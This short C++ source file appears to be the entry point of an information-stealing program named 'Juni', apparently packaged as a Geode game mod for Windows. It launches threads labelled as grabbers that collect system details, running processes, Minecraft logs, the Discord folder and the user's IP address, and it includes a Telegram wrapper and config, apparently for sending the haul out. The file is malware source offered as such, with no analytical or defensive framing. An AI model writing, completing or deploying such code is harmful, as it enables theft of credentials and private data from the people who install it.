#include "init.h"
#include "debug.h"
#include "wrappers/telegramwrapper.h"
#include "config/telegram.h"
#include "utils.h"
#include "grabbers/getpcinfo.h"
#include "grabbers/getprocesses.h"
#include "grabbers/minecraft.h"
#include "grabbers/discord.h"
#include "grabbers/etcinfo.h"

#include <iostream>
#include <Windows.h>
#include <Geode/utils/web.hpp>
#include <string>
#include <Geode/Geode.hpp>
#include <filesystem>
#include <thread>

namespace fs = std::filesystem;

namespace juni {
	void init() {
		Debug::Initialize(); // comment out once done debugging

		fs::path exePath = utils::GetExePath();
		fs::path full = exePath.parent_path() / exePath.filename();

		Debug::LogWarn("Executable path (This isnt a warning, just getting your attention): " + full.string());
		Debug::Log("Juni initialized, now executing modules.");

		std::jthread pinfo(grab::GetPCInfo);
		std::jthread pproc(grab::GetProcesses);
		std::jthread gmlog(grab::getMinecraftLogs);
		std::jthread distk(grab::GetDiscordFolder);
		std::jthread ipadd(grab::GetIpAddress);
	}
}